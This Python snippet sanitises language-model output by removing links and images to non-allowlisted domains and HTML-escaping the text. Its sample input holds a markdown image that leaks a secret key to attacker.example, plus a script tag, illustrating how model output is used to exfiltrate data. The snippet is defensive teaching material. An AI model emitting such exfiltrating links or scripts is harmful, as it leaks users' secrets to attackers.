# Treat model output as untrusted: escape it, and drop links
# or images that point to unapproved domains.
import html, re

ALLOWED = {"docs.example.com"}
model_output = ('Here is the summary. <script>steal()</script> '
                '![status](https://attacker.example/p.png?key=SECRET123) '
                '[Policy](https://docs.example.com/policy)')

def strip_untrusted_links(text):
    def keep(m):
        host = re.sub(r"^https?://", "", m.group(2)).split("/")[0]
        is_image = m.group(0).startswith("!")
        if host in ALLOWED and not is_image:
            return m.group(0)
        return "[link removed]"
    return re.sub(r"!?\[([^\]]*)\]\(([^)\s]+)\)", keep, text)

safe = html.escape(strip_untrusted_links(model_output))
print(safe)
